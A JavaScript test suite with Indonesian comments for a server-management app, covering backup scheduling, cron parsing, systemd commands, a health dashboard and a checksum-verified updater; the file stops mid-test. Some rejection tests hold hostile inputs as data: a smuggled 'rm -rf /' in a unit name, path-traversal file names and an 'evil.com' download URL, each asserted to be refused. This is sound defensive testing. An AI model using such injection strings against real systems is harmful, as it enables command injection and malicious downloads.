'use strict';

/** Tes: cadangan database terjadwal, cron, service systemd, dashboard semua server. */
const assert = require('assert');
const fs = require('fs');
const os = require('os');
const path = require('path');
const zlib = require('zlib');
const { Store } = require('../src/main/store');
const { SSHManager } = require('../src/main/ssh-manager');
const bk = require('../src/main/db-backup');
const cron = require('../src/shared/cron-util');
const { CronManager, hashOf } = require('../src/main/cron-manager');
const svc = require('../src/main/services');
const fleetLib = require('../src/main/fleet');
const { fromEvent } = require('../src/main/notify');
const upd = require('../src/main/updater');
const net = require('net');
const { DemoServer } = require('../src/main/demo-server');
const { Client } = require('ssh2');
const { TunnelManager } = require('../src/main/tunnels');
const crypto = require('crypto');
const { startLocalSsh } = require('./helpers/localssh');

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'abux-ops-'));
const fakeCrypto = { isAvailable: () => true, encrypt: (s) => Buffer.from(s), decrypt: (b) => b.toString() };
const LINUX = process.platform === 'linux';
let passed = 0;
async function test(name, fn) { try { await fn(); passed++; console.log('  ok  ' + name); } catch (e) { console.error('FAIL  ' + name + '\n      ' + (e.stack || e)); process.exitCode = 1; } }
const testL = (name, fn) => (LINUX ? test(name, fn) : (console.log('  skip ' + name + ' (butuh Linux)'), Promise.resolve()));
const rejects = async (fn, re) => { let err = null; try { await fn(); } catch (e) { err = e; } assert.ok(err, 'seharusnya gagal'); if (re) assert.ok(re.test(err.message), `pesan "${err.message}" tidak cocok ${re}`); return err; };
const D = (y, m, d, hh = 0, mm = 0) => new Date(y, m - 1, d, hh, mm, 0, 0);
const END = '\n-- Selesai\n';

(async () => {
  // =============== cadangan terjadwal: murni ===============
  const job = (o) => bk.normalizeJob({ name: 'Toko', connId: 'c1', database: 'shop', folder: path.join(tmp, 'bk'), freq: 'daily', time: '02:00', ...o });

  await test('cadangan: validasi masukan jadwal', () => {
    const j = job({});
    assert.strictEqual(j.keep, 7); assert.strictEqual(j.gzip, true); assert.strictEqual(j.enabled, true); assert.strictEqual(j.time, '02:00');
    assert.strictEqual(job({ time: '2:05' }).time, '02:05');
    for (const bad of [{ name: '' }, { name: '***' }, { connId: '' }, { database: '' }, { folder: 'relatif/path' }, { freq: 'tiap-detik' }, { time: '25:00' }, { time: 'abc' }, { keep: 0 }, { keep: 400 }, { weekday: 9 }]) assert.throws(() => job(bad), bk.BackupError, JSON.stringify(bad));
  });

  await test('cadangan: jadwal harian, mingguan, per jam (slot terakhir, berikutnya, jatuh tempo)', () => {
    const d = job({ time: '02:00' });
    assert.deepStrictEqual(bk.lastSlot(d, D(2026, 12, 1, 10, 0)), D(2026, 12, 1, 2, 0));
    assert.deepStrictEqual(bk.lastSlot(d, D(2026, 12, 1, 1, 59)), D(2026, 11, 30, 2, 0));
    assert.deepStrictEqual(bk.nextSlot(d, D(2026, 12, 1, 10, 0)), D(2026, 12, 2, 2, 0));
    const w = job({ freq: 'weekly', weekday: 1, time: '03:30' }); // Senin
    assert.deepStrictEqual(bk.lastSlot(w, D(2026, 12, 1, 10, 0)), D(2026, 11, 30, 3, 30)); // 1 Des 2026 = Selasa
    assert.deepStrictEqual(bk.nextSlot(w, D(2026, 12, 1, 10, 0)), D(2026, 12, 7, 3, 30));
    assert.deepStrictEqual(bk.lastSlot(job({ freq: 'weekly', weekday: 2, time: '12:00' }), D(2026, 12, 1, 10, 0)), D(2026, 11, 24, 12, 0));
    const hr = job({ freq: 'hourly', time: '00:15' });
    assert.deepStrictEqual(bk.lastSlot(hr, D(2026, 12, 1, 10, 10)), D(2026, 12, 1, 9, 15));
    assert.deepStrictEqual(bk.nextSlot(hr, D(2026, 12, 1, 10, 20)), D(2026, 12, 1, 11, 15));
    // jatuh tempo: tidak langsung berjalan saat dibuat, berjalan saat slot terlewati (catch-up), sekali saja
    d.lastAttempt = D(2026, 12, 1, 9, 0).getTime();
    assert.strictEqual(bk.isDue(d, D(2026, 12, 1, 10, 0)), false);
    d.lastAttempt = D(2026, 11, 30, 2, 0).getTime();
    assert.strictEqual(bk.isDue(d, D(2026, 12, 1, 10, 0)), true);
    d.lastAttempt = D(2026, 12, 1, 10, 0).getTime();
    assert.strictEqual(bk.isDue(d, D(2026, 12, 1, 11, 0)), false);
    d.enabled = false; d.lastAttempt = 0;
    assert.strictEqual(bk.isDue(d, D(2026, 12, 1, 10, 0)), false);
    assert.strictEqual(bk.describeSchedule(job({ freq: 'weekly', weekday: 0, time: '04:00' })), 'Setiap Minggu pukul 04:00');
  });

  await test('cadangan: pemangkasan hanya menyentuh berkas milik jadwal itu, tahan nama aneh', () => {
    const folder = path.join(tmp, 'prune'); fs.mkdirSync(folder);
    const j = bk.normalizeJob({ name: 'Toko.Utama', connId: 'c', database: 'shop', folder, freq: 'daily', time: '01:00', keep: 2 });
    const mk = (n) => fs.writeFileSync(path.join(folder, n), 'x');
    for (const s of ['20260101-010000', '20260102-010000', '20260103-010000', '20260104-010000']) mk(`Toko.Utama-${s}.sql.gz`);
    mk('Toko.Utama-20260105-010000.sql'); mk('TokoXUtama-20260101-010000.sql.gz'); mk('Toko.Utama-catatan.txt'); mk('lain-20260101-010000.sql.gz');
    const gone = bk.prune(j);
    assert.deepStrictEqual(gone.sort(), ['Toko.Utama-20260101-010000.sql.gz', 'Toko.Utama-20260102-010000.sql.gz', 'Toko.Utama-20260103-010000.sql.gz'].sort());
    assert.deepStrictEqual(fs.readdirSync(folder).sort(), ['Toko.Utama-20260104-010000.sql.gz', 'Toko.Utama-20260105-010000.sql', 'TokoXUtama-20260101-010000.sql.gz', 'Toko.Utama-catatan.txt', 'lain-20260101-010000.sql.gz'].sort());
  });

  await test('cadangan: verifikasi menangkap berkas kosong, terpotong, gzip rusak', async () => {
    const f = path.join(tmp, 'v.sql'); const g = path.join(tmp, 'v.sql.gz');
    fs.writeFileSync(f, 'CREATE TABLE t(a int);\n' + END); assert.ok((await bk.verifyBackup(f)).size > 0);
    fs.writeFileSync(g, zlib.gzipSync('CREATE TABLE t(a int);\n' + END)); assert.ok((await bk.verifyBackup(g)).size > 0);
    fs.writeFileSync(f, ''); await rejects(() => bk.verifyBackup(f), /kosong/);
    fs.writeFileSync(f, 'CREATE TABLE t(a int);\nINSERT INTO'); await rejects(() => bk.verifyBackup(f), /tidak lengkap/);
    const full = zlib.gzipSync('x'.repeat(5000) + END); fs.writeFileSync(g, full.subarray(0, full.length - 12)); await rejects(() => bk.verifyBackup(g), /gzip rusak|tidak lengkap/);
    fs.writeFileSync(g, 'bukan gzip'); await rejects(() => bk.verifyBackup(g), /gzip rusak/);
    fs.writeFileSync(g + '.part', zlib.gzipSync('a' + END)); assert.ok((await bk.verifyBackup(g + '.part', true)).size > 0, 'berkas .part gzip diverifikasi lewat flag');
  });

  // =============== penjadwal dengan ssh/db tiruan ===============
  const mkSched = (over = {}) => {
    const store = new Store({ filePath: path.join(tmp, 'sched-' + Math.random() + '.json'), crypto: fakeCrypto });
    const host = store.saveHost({ name: 'H', hostname: '127.0.0.1', port: 22, username: 'u', authType: 'password', password: 'pw' });
    const conn = store.saveDbConn({ name: 'Toko', hostId: host.id, user: 'app', database: 'shop', password: 'dbpw', readOnly: true });
    const calls = []; const events = [];
    let nowV = D(2026, 12, 1, 10, 0);
    const ssh = { connect: async (o) => { calls.push(['connect', o.knownOnly]); if (over.sshFail) throw over.sshFail; }, close: () => calls.push(['close']) };
    const dbm = {
      connect: async (o) => { calls.push(['dbconnect', o.dedicated]); return { id: 'S1' }; },
      disconnect: () => calls.push(['dbdisconnect']),
      dumpDatabase: async (id, o) => { calls.push(['dump', o.database, o.gzip, o.includeData]); if (over.dumpFail) throw new Error(over.dumpFail); fs.writeFileSync(o.filePath, o.gzip ? zlib.gzipSync('-- data\n' + END) : '-- data\n' + END); if (over.truncate) fs.writeFileSync(o.filePath, 'rusak'); },
    };
    const s = new bk.BackupScheduler({ store, ssh, dbm, emit: (c, p) => events.push([c, p]), now: () => nowV, tickMs: 1e9 });
    return { s, store, conn, calls, events, setNow: (d) => { nowV = d; } };
  };

  await test('cadangan: simpan jadwal (password DB wajib tersimpan, nama unik per folder, folder dibuat)', async () => {
    const { s, conn, store } = mkSched();
    const folder = path.join(tmp, 'sv', 'baru');
    const j = s.save({ name: 'Harian', connId: conn.id, database: 'shop', folder, freq: 'daily', time: '02:00' });
    assert.ok(fs.existsSync(folder)); assert.ok(j.id);
    assert.throws(() => s.save({ name: 'Harian', connId: conn.id, database: 'shop', folder, freq: 'daily', time: '03:00' }), /nama itu di folder yang sama/);
    const e = s.save({ id: j.id, name: 'Harian', connId: conn.id, database: 'shop', folder, freq: 'weekly', weekday: 3, time: '04:00', keep: 3 });
    assert.strictEqual(e.freq, 'weekly'); assert.strictEqual(s.list().length, 1);
    const nopw = store.saveDbConn({ name: 'Tanpa', hostId: conn.hostId, user: 'x', database: 'd' });
    assert.throws(() => s.save({ name: 'X', connId: nopw.id, database: 'd', folder, freq: 'daily', time: '01:00' }), /belum menyimpan password/);
    assert.throws(() => s.save({ name: 'Y', connId: 'tidak-ada', database: 'd', folder, freq: 'daily', time: '01:00' }), /tidak ditemukan/);
    s.remove(j.id); assert.strictEqual(s.list().length, 0);
  });

  await test('cadangan: berhasil → berkas ada, urutan panggilan benar, sesi ditutup, hasil dan peristiwa tercatat, cadangan lama dipangkas', async () => {
    const { s, conn, calls, events, setNow } = mkSched();
    const folder = path.join(tmp, 'run1');
    const j = s.save({ name: 'Run', connId: conn.id, database: 'shop', folder, freq: 'daily', time: '02:00', keep: 2 });
    for (let i = 0; i < 3; i++) { setNow(D(2026, 12, 1 + i, 3, 0)); await s.runNow(j.id); }
    const files = fs.readdirSync(folder).filter((n) => n.endsWith('.gz')).sort();
    assert.strictEqual(files.length, 2, 'keep=2');
    assert.ok(!fs.readdirSync(folder).some((n) => n.endsWith('.part')));
    assert.deepStrictEqual(calls.slice(0, 6).map((c) => c[0]), ['connect', 'dbconnect', 'dump', 'dbdisconnect', 'close', 'connect']);
    assert.strictEqual(calls[0][1], true, 'koneksi latar belakang hanya ke host yang sudah dikenal');
    assert.strictEqual(calls[1][1], true, 'sesi DB khusus, tidak berbagi dengan UI');
    const last = s.list()[0].lastResult; assert.ok(last.ok && last.size > 0 && last.file.endsWith('.sql.gz'));
    assert.strictEqual(s.list()[0].history.length, 3);
    const end = events.filter((e) => e[1].type === 'end').pop()[1];
    assert.ok(end.result.ok); assert.strictEqual(fromEvent('backup:event', end).title, 'Cadangan database selesai');
  });

  await test('cadangan: gagal (SSH, dump, berkas terpotong) → tidak ada berkas, galat jelas, notifikasi gagal; tetap menyala untuk jadwal berikutnya', async () => {
    for (const [over, re] of [[{ dumpFail: 'Access denied' }, /Access denied/], [{ truncate: true }, /gzip rusak|tidak lengkap/], [{ sshFail: Object.assign(new Error('x'), { code: 'NEEDS_SECRET' }) }, /Kredensial belum tersimpan/], [{ sshFail: Object.assign(new Error('Host key server ini belum dikenal.'), { code: 'HOSTKEY_UNKNOWN' }) }, /belum dikenal/]]) {
      const { s, conn, calls, events } = mkSched(over);
      const folder = path.join(tmp, 'fail-' + Math.random().toString(36).slice(2));
      const j = s.save({ name: 'F', connId: conn.id, database: 'shop', folder, freq: 'daily', time: '02:00' });
      await rejects(() => s.runNow(j.id));
      assert.deepStrictEqual(fs.readdirSync(folder), [], 'tidak meninggalkan berkas sebagian');
      const r = s.list()[0].lastResult; assert.ok(!r.ok); assert.ok(re.test(r.error), r.error);
      assert.ok(calls.some((c) => c[0] === 'close'), 'sesi SSH selalu ditutup');
      const n = fromEvent('backup:event', events.filter((e) => e[1].type === 'end').pop()[1]); assert.strictEqual(n.title, 'Cadangan database GAGAL');
      assert.strictEqual(s.running.size, 0);
    }
  });

  await test('cadangan: tick menjalankan yang jatuh tempo (catch-up sekali), melewati yang mati, antre satu per satu, tidak dobel', async () => {
    const { s, conn, calls, setNow } = mkSched();
    const f = (n) => path.join(tmp, 'tick-' + n);
    const a = s.save({ name: 'A', connId: conn.id, database: 'a', folder: f('a'), freq: 'daily', time: '02:00' });
    const b = s.save({ name: 'B', connId: conn.id, database: 'b', folder: f('b'), freq: 'daily', time: '02:00', enabled: false });
    const c = s.save({ name: 'C', connId: conn.id, database: 'c', folder: f('c'), freq: 'daily', time: '02:00' });
    s.tick(); await new Promise((r) => setTimeout(r, 50));
    assert.strictEqual(calls.filter((x) => x[0] === 'dump').length, 0, 'baru dibuat → belum jatuh tempo');
    setNow(D(2026, 12, 2, 2, 5)); // slot 02:00 terlewati
    s.tick(); s.tick();
    for (let i = 0; i < 100 && (s.running.size || s.queue.length || s.busy); i++) await new Promise((r) => setTimeout(r, 20));
    assert.deepStrictEqual(calls.filter((x) => x[0] === 'dump').map((x) => x[1]).sort(), ['a', 'c'], 'B nonaktif; masing-masing sekali');
    s.tick(); await new Promise((r) => setTimeout(r, 50));
    assert.strictEqual(calls.filter((x) => x[0] === 'dump').length, 2, 'tidak jalan lagi sebelum slot berikutnya');
    assert.ok(fs.readdirSync(f('a')).length === 1 && !fs.existsSync(f('b')) === false);
    await rejects(() => s.remove('x-x'), undefined).catch(() => {});
    assert.ok(a && b && c);
  });

  await test('cadangan: koneksi DB yang dihapus memberi pesan jelas', async () => {
    const { s, conn, store } = mkSched();
    const j = s.save({ name: 'Z', connId: conn.id, database: 'shop', folder: path.join(tmp, 'gone'), freq: 'daily', time: '02:00' });
    store.removeDbConn(conn.id);
    await rejects(() => s.runNow(j.id), /sudah dihapus/);
  });

  // =============== cron: murni ===============
  await test('cron: parse/serialize mempertahankan komentar, env, baris kosong; job nonaktif; tolak baris rusak', () => {
    const t = 'MAILTO=a@b.c\n# komentar\n*/5 * * * * /usr/bin/php artisan schedule:run >> /dev/null 2>&1\n#abux-off 0 2 * * * /root/backup.sh\n\n@reboot /opt/start.sh\n';
    const p = cron.parse(t);
    assert.deepStrictEqual(p.map((e) => e.type), ['raw', 'raw', 'job', 'job', 'raw', 'job']);
    assert.strictEqual(p[3].enabled, false); assert.strictEqual(p[3].command, '/root/backup.sh');
    assert.strictEqual(cron.serialize(p), t);
    p[3].enabled = true; assert.ok(cron.serialize(p).includes('\n0 2 * * * /root/backup.sh\n'));
    assert.strictEqual(cron.parse('99 * * * * x')[0].type, 'invalid');
    assert.strictEqual(cron.parse('# 5 4 * * * ini komentar biasa')[0].type, 'raw');
    assert.strictEqual(cron.parse('')[0], undefined);
  });

  await test('cron: validasi ekspresi, deskripsi Indonesia, jadwal berikutnya', () => {
    for (const ok of ['* * * * *', '*/15 0-6 1,15 * mon-fri', '0 0 * * 7', '@daily', '@reboot', '5 4 * jan sun']) assert.strictEqual(cron.validateExpr(ok), null, ok);
    for (const bad of ['60 * * * *', '* 24 * * *', '* * 0 * *', '* * * 13 *', '*/0 * * * *', '5-1 * * * *', '* * *', 'a b c d e', '1//2 * * * *']) assert.ok(cron.validateExpr(bad), bad);
    const d = cron.describe;
    assert.strictEqual(d('* * * * *'), 'Setiap menit'); assert.strictEqual(d('*/5 * * * *'), 'Setiap 5 menit'); assert.strictEqual(d('30 * * * *'), 'Pada menit ke-30 setiap jam');
    assert.strictEqual(d('0 2 * * *'), 'Setiap hari pukul 02:00'); assert.strictEqual(d('0 2 * * 1-5'), 'Setiap Senin–Jumat pukul 02:00'); assert.strictEqual(d('15 3 * * 0'), 'Setiap Minggu pukul 03:15');
    assert.strictEqual(d('0 0 1 * *'), 'Setiap tanggal 1 pukul 00:00'); assert.strictEqual(d('@reboot'), 'Setiap kali server menyala'); assert.strictEqual(d('@daily'), 'Setiap hari pukul 00:00');
    const from = new Date(Date.UTC(2026, 11, 1, 10, 30));
    assert.deepStrictEqual(cron.nextRuns('0 2 * * *', from, 2).map((x) => x.toISOString()), ['2026-12-02T02:00:00.000Z', '2026-12-03T02:00:00.000Z']);
    assert.deepStrictEqual(cron.nextRuns('0 9 * * 1', from, 1).map((x) => x.toISOString()), ['2026-12-07T09:00:00.000Z']);
    assert.deepStrictEqual(cron.nextRuns('0 0 29 2 *', from, 1).map((x) => x.toISOString()), ['2028-02-29T00:00:00.000Z']);
    assert.deepStrictEqual(cron.nextRuns('* * * * *', from, 1).map((x) => x.toISOString()), ['2026-12-01T10:31:00.000Z']);
    assert.ok(cron.validateJob({ expr: '* * * * *', command: 'a\nb' }) && cron.validateJob({ expr: '* * * * *', command: '  ' }) && !cron.validateJob({ expr: '* * * * *', command: 'ls' }));
    // dom dan dow dua-duanya dibatasi → salah satu cocok (aturan cron)
    const r = cron.nextRuns('0 0 13 * 5', new Date(Date.UTC(2026, 10, 30)), 3).map((x) => x.toISOString().slice(0, 10));
    assert.deepStrictEqual(r, ['2026-12-04', '2026-12-11', '2026-12-13']);
  });

  // =============== systemd: murni ===============
  const LIST = `ssh.service loaded active running OpenBSD Secure Shell server
nginx.service loaded failed failed A high performance web server
cron.service loaded active running Regular background program processing daemon
old.service not-found inactive dead old.service
getty@.service loaded inactive dead Getty template
backup.service loaded inactive dead Daily backup
__FILES__
ssh.service enabled enabled
nginx.service enabled enabled
cron.service enabled enabled
backup.service static -
ghost.service disabled enabled
getty@.service enabled enabled`;
  await test('service: parse gabungan, urutan (gagal dulu), tanpa template/not-found', () => {
    const l = svc.parseList(LIST);
    assert.deepStrictEqual(l.map((u) => u.unit), ['nginx.service', 'cron.service', 'ssh.service', 'backup.service', 'ghost.service']);
    assert.strictEqual(l[0].active, 'failed'); assert.strictEqual(l[0].enabled, 'enabled'); assert.strictEqual(l[3].enabled, 'static'); assert.strictEqual(l[4].active, 'inactive');
  });

  await test('service: perintah aman — nama unit divalidasi, aksi dibatasi, unit penting dilindungi, sudo -n', () => {
    assert.ok(/^systemctl restart -- 'nginx.service' 2>&1;/.test(svc.actionCmd('restart', 'nginx.service', false)));
    assert.ok(svc.actionCmd('enable-now', 'app.service', true).startsWith("sudo -n systemctl enable --now -- 'app.service'"));
    for (const bad of ['nginx', 'a;rm -rf /.service', '$(x).service', '../x.service', '', 'a b.service', "x'.service"]) assert.throws(() => svc.actionCmd('start', bad, false), /tidak valid/, bad);
    assert.throws(() => svc.actionCmd('rm', 'a.service'), /tidak dikenal/);
    for (const u of ['ssh.service', 'sshd.service', 'systemd-logind.service', 'NetworkManager.service', 'dbus.service']) { assert.throws(() => svc.actionCmd('stop', u), /dilindungi/, u); assert.throws(() => svc.actionCmd('disable-now', u), /dilindungi/, u); }
    assert.ok(svc.actionCmd('restart', 'ssh.service'), 'restart ssh diizinkan');
    assert.ok(/journalctl -u 'a.service' -n 200 /.test(svc.logsCmd('a.service')) && /-n 1000 /.test(svc.logsCmd('a.service', { lines: 99999 })) && /-n 20 /.test(svc.logsCmd('a.service', { lines: 1 })));
  });

  // =============== dashboard: murni ===============
  const SNAP = 'HOSTNAME=web1\nOS=Ubuntu 24.04\nUPTIME=90061.5\nLOAD=0.50 0.40 0.30\nCORES=2\nCPU=12\nMEM=4000000 3000000\nDISK=100000000 50000000 50\nUPDATES=3\nREBOOT=0\nFAILED=0\n';
  await test('dashboard: parse snapshot dan penilaian kesehatan (ambang, alasan, data hilang)', () => {
    const s = fleetLib.parseSnapshot(SNAP);
    assert.strictEqual(s.hostname, 'web1'); assert.strictEqual(s.cores, 2); assert.strictEqual(s.mem.total, 4000000 * 1024); assert.strictEqual(s.disk.pct, 50); assert.strictEqual(s.updates, 3); assert.deepStrictEqual(s.load, [0.5, 0.4, 0.3]);
    let a = fleetLib.assess(s); assert.strictEqual(a.status, 'ok'); assert.ok(a.reasons.some((r) => /3 pembaruan/.test(r.text) && r.level === 'info'));
    assert.strictEqual(fleetLib.assess({ ...s, disk: { ...s.disk, pct: 90 } }).status, 'warn');
    a = fleetLib.assess({ ...s, disk: { ...s.disk, pct: 97 } }); assert.strictEqual(a.status, 'crit'); assert.ok(/Disk hampir penuh/.test(a.reasons[0].text));
    assert.strictEqual(fleetLib.assess({ ...s, mem: { total: 100, available: 4 } }).status, 'crit');
    assert.strictEqual(fleetLib.assess({ ...s, load: [3, 3, 3] }).status, 'warn'); assert.strictEqual(fleetLib.assess({ ...s, load: [5, 3, 3] }).status, 'crit');
    assert.strictEqual(fleetLib.assess({ ...s, failedUnits: 2 }).status, 'warn'); assert.strictEqual(fleetLib.assess({ ...s, reboot: true }).status, 'warn');
    const empty = fleetLib.parseSnapshot('OS=Foo\nUPDATES=\nCPU=\n');
    assert.strictEqual(empty.mem, null); assert.strictEqual(empty.disk, null); assert.strictEqual(empty.updates, null); assert.strictEqual(fleetLib.assess(empty).status, 'ok');
    assert.strictEqual(fleetLib.classifyError({ code: 'NEEDS_SECRET' }).status, 'nocred'); assert.strictEqual(fleetLib.classifyError({ code: 'HOSTKEY_UNKNOWN', message: 'm' }).status, 'unverified'); assert.strictEqual(fleetLib.classifyError(new Error('ECONNREFUSED')).status, 'offline'); assert.strictEqual(fleetLib.classifyError({ code: 'HOSTKEY_CHANGED', message: 'm' }).status, 'error');
  });

  // =============== pembaruan aplikasi: unduh + verifikasi ===============
  const REPO = 'acme/abux';
  const payload = Buffer.from('ini isi installer palsu '.repeat(5000));
  const sha = crypto.createHash('sha256').update(payload).digest('hex');
  const asset = (o = {}) => ({ name: 'Abux-9.9.9-win-x64.exe', url: `https://github.com/${REPO}/releases/download/v9.9.9/Abux-9.9.9-win-x64.exe`, size: payload.length, sha256: sha, ...o });
  const okFetch = (buf = payload, status = 200) => async () => new Response(status === 200 ? buf : 'x', { status, headers: { 'content-length': String(buf.length) } });

  await test('pembaruan: digest dan SHA256SUMS dibaca; aset checksum tidak dipilih sebagai installer', async () => {
    assert.strictEqual(upd.parseDigest('sha256:' + sha.toUpperCase()), sha); assert.strictEqual(upd.parseDigest('md5:abc'), null); assert.strictEqual(upd.parseDigest(undefined), null);
    const sums = `${sha}  Abux-9.9.9-win-x64.exe\n${'a'.repeat(64)} *Abux-9.9.9-linux-x64.AppImage\n`;
    assert.strictEqual(upd.findSum(sums, 'Abux-9.9.9-win-x64.exe'), sha); assert.strictEqual(upd.findSum(sums, 'Abux-9.9.9-linux-x64.AppImage'), 'a'.repeat(64)); assert.strictEqual(upd.findSum(sums, 'tidak-ada.exe'), null);
    const a = asset();
    const rel = { tag_name: 'v9.9.9', html_url: `https://github.com/${REPO}/releases/tag/v9.9.9`, assets: [{ name: 'SHA256SUMS.txt', browser_download_url: `https://github.com/${REPO}/releases/download/v9.9.9/SHA256SUMS.txt` }, { name: a.name, browser_download_url: a.url, size: a.size }] };
    const f = async (url) => (url.endsWith('SHA256SUMS.txt') ? new Response(sums) : new Response(JSON.stringify(rel), { status: 200 }));
    const r = await upd.checkForUpdate({ repo: REPO, current: '1.0.0', platform: 'win32', arch: 'x64', fetchImpl: f });
    assert.strictEqual(r.asset.sha256, sha); assert.strictEqual(r.asset.name, a.name);
    rel.assets[1].digest = 'sha256:' + 'b'.repeat(64);
    assert.strictEqual((await upd.checkForUpdate({ repo: REPO, current: '1.0.0', platform: 'win32', arch: 'x64', fetchImpl: f })).asset.sha256, 'b'.repeat(64), 'digest API didahulukan');
    rel.assets = [rel.assets[1]]; delete rel.assets[0].digest;
    assert.strictEqual((await upd.checkForUpdate({ repo: REPO, current: '1.0.0', platform: 'win32', arch: 'x64', fetchImpl: f })).asset.sha256, null, 'tanpa digest dan tanpa SHA256SUMS → tidak ada hash');
    assert.strictEqual(upd.installAction('win32', 'a.exe'), 'open'); assert.strictEqual(upd.installAction('darwin', 'a.dmg'), 'open'); assert.strictEqual(upd.installAction('linux', 'a.AppImage'), 'reveal'); assert.strictEqual(upd.installAction('darwin', 'a.zip'), 'reveal');
  });

  await test('pembaruan: unduhan cocok → berkas ada, tanpa sisa .part, progres dilaporkan', async () => {
    const dir = path.join(tmp, 'upd1'); const prog = [];
    const r = await upd.downloadUpdate({ asset: asset(), repo: REPO, dir, fetchImpl: okFetch(), onProgress: (p) => prog.push(p) });
    assert.strictEqual(fs.readFileSync(r.path).length, payload.length); assert.strictEqual(r.sha256, sha);
    assert.deepStrictEqual(fs.readdirSync(dir), ['Abux-9.9.9-win-x64.exe']);
    assert.ok(prog.length >= 1 && prog[prog.length - 1].received === payload.length);
  });

  await test('pembaruan: ditolak dan tanpa sisa untuk checksum salah, tanpa checksum, URL asing, nama jahat, HTTP galat, terlalu besar, terputus, dibatalkan', async () => {
    const dir = path.join(tmp, 'upd2');
    const left = () => (fs.existsSync(dir) ? fs.readdirSync(dir) : []);
    await rejects(() => upd.downloadUpdate({ asset: asset({ sha256: 'c'.repeat(64) }), repo: REPO, dir, fetchImpl: okFetch() }), /TIDAK cocok/); assert.deepStrictEqual(left(), []);
    let e = await rejects(() => upd.downloadUpdate({ asset: asset({ sha256: null }), repo: REPO, dir, fetchImpl: okFetch() }), /checksum/i); assert.strictEqual(e.code, 'NO_HASH');
    e = await rejects(() => upd.downloadUpdate({ asset: asset({ sha256: 'xyz' }), repo: REPO, dir, fetchImpl: okFetch() })); assert.strictEqual(e.code, 'NO_HASH');
    for (const url of ['https://evil.com/a.exe', `https://github.com/lain/abux/releases/download/v1/Abux-9.9.9-win-x64.exe`, `http://github.com/${REPO}/releases/download/v1/a.exe`, `https://github.com/${REPO}/archive/main.zip`]) { e = await rejects(() => upd.downloadUpdate({ asset: asset({ url }), repo: REPO, dir, fetchImpl: okFetch() })); assert.strictEqual(e.code, 'BAD_URL', url); }
    for (const name of ['../../evil.exe', 'a b.exe', 'x.sh', 'a/b.exe', '.exe', 'Abux.exe;rm']) { e = await rejects(() => upd.downloadUpdate({ asset: asset({ name }), repo: REPO, dir, fetchImpl: okFetch() })); assert.ok(['BAD_NAME', 'BAD_URL'].includes(e.code), name + ' ' + e.code); }
    e = await rejects(() => upd.downloadUpdate({ asset: asset(), repo: REPO, dir, fetchImpl: okFetch(payload, 404) })); assert.strictEqual(e.code, 'HTTP');
    e = await rejects(() => upd.downloadUpdate({ asset: asset({ size: upd.MAX_DOWNLOAD + 1 }), repo: REPO, dir, fetchImpl: async () => new Response('x', { headers: { 'content-length': String(upd.MAX_DOWNLOAD + 1) } }) })); assert.strictEqual(e.code, 'TOO_BIG');
    const cut = async () => new Response(new ReadableStream({ start(c) { c.enqueue(payload.subarray(0, 1000)); }, pull(c) { c.error(new Error('koneksi putus')); } }));
    e = await rejects(() => upd.downloadUpdate({ asset: asset(), repo: REPO, dir, fetchImpl: cut })); assert.strictEqual(e.code, 'NETWORK'); assert.deepStrictEqual(left(), [], 'terputus tidak meninggalkan .part');
    const ac = new AbortController();
    const slow = async () => new Response(new ReadableStream({ start(c) { c.enqueue(payload.subarray(0, 100)); ac.abort(); c.enqueue(payload.subarray(100, 200)); c.close(); } }));
    e = await rejects(() => upd.downloadUpdate({ asset: asset(), repo: REPO, dir, fetchImpl: slow, signal: ac.signal })); assert.strictEqual(e.code, 'ABORTED'); assert.deepStrictEqual(left(), []);
  });

  // =============== lewat SSH sungguhan (server tiruan menjalankan sh lokal) ===============
  const shim = path.join(tmp, 'bin'); fs.mkdirSync(shim);
  const cstore = path.join(tmp, 'crontab.txt');
  fs.writeFileSync(path.join(shim, 'crontab'), `#!/bin/sh
F='${cstore}'
if [ "$1" = "-l" ]; then if [ -f "$F" ]; then cat "$F"; exit 0; else echo "no crontab for tester" >&2; exit 1; fi; fi
if [ "$1" = "-" ]; then cat > "$F"; exit 0; fi
exit 2
`, { mode: 0o755 });
  const sctl = path.join(tmp, 'units.txt');
  fs.writeFileSync(sctl, 'app.service');
  fs.writeFileSync(path.join(shim, 'systemctl'), `#!/bin/sh
S='${path.join(tmp, 'state.txt')}'
case "$1" in
  list-units) echo "app.service loaded $(cat "$S" 2>/dev/null || echo inactive) running Contoh aplikasi"; echo "bad.service loaded failed failed Rusak";;
  list-unit-files) echo "app.service enabled enabled"; echo "bad.service disabled enabled";;
  restart|start) echo active > "$S"; echo "dimulai";;
  stop) echo inactive > "$S";;
  is-active) cat "$S" 2>/dev/null || echo inactive;;
  status) echo "● app.service - Contoh";;
  --failed) echo "bad.service loaded failed failed Rusak";;
  *) exit 1;;
esac
`, { mode: 0o755 });
  fs.writeFileSync(path.join(shim, 'journalctl'), '#!/bin/sh\necho "log baris 1"; echo "log baris 2"\n', { mode: 0o755 });

  if (LINUX) {
    const home = path.join(tmp, 'home'); fs.mkdirSync(home);
    const srv = await startLocalSsh({ env: { ...process.env, PATH: shim + ':' + process.env.PATH, HOME: home } });
    const store = new Store({ filePath: path.join(tmp, 'ssh.json'), crypto: fakeCrypto });
    const events = [];
    let auto = false;
    const ssh = new SSHManager({ store, emit: (c, p) => { events.push([c, p]); if (c === 'ssh:hostkey-prompt' && auto) setTimeout(() => ssh.answerHostKey(p.promptId, true), 0); } });
    const host = store.saveHost({ name: 'Lokal', hostname: '127.0.0.1', port: srv.port, username: 'tester', authType: 'password', password: 'x' });

    await test('latar belakang: host key belum dikenal ditolak tanpa memunculkan prompt (knownOnly); sesudah dikenal bisa tersambung', async () => {
      const err = await rejects(() => ssh.connect({ sessionId: 'bg-1', hostId: host.id, knownOnly: true }), /belum dikenal/);
      assert.strictEqual(err.code, 'HOSTKEY_UNKNOWN');
      assert.ok(!events.some((e) => e[0] === 'ssh:hostkey-prompt'), 'tidak boleh memunculkan dialog');
      const f = new fleetLib.FleetManager({ store, ssh });
      const r = await f.check(host.id);
      assert.strictEqual(r.status, 'unverified');
      auto = true; await ssh.connect({ sessionId: 'S', hostId: host.id }); auto = false;
      await ssh.connect({ sessionId: 'bg-2', hostId: host.id, knownOnly: true }); ssh.close('bg-2');
    });

    await test('cron: baca kosong → tulis → baca ulang; cadangan dibuat, konflik terdeteksi, baris tidak valid ditolak', async () => {
      const cm = new CronManager({ ssh });
      const r0 = await cm.read('S');
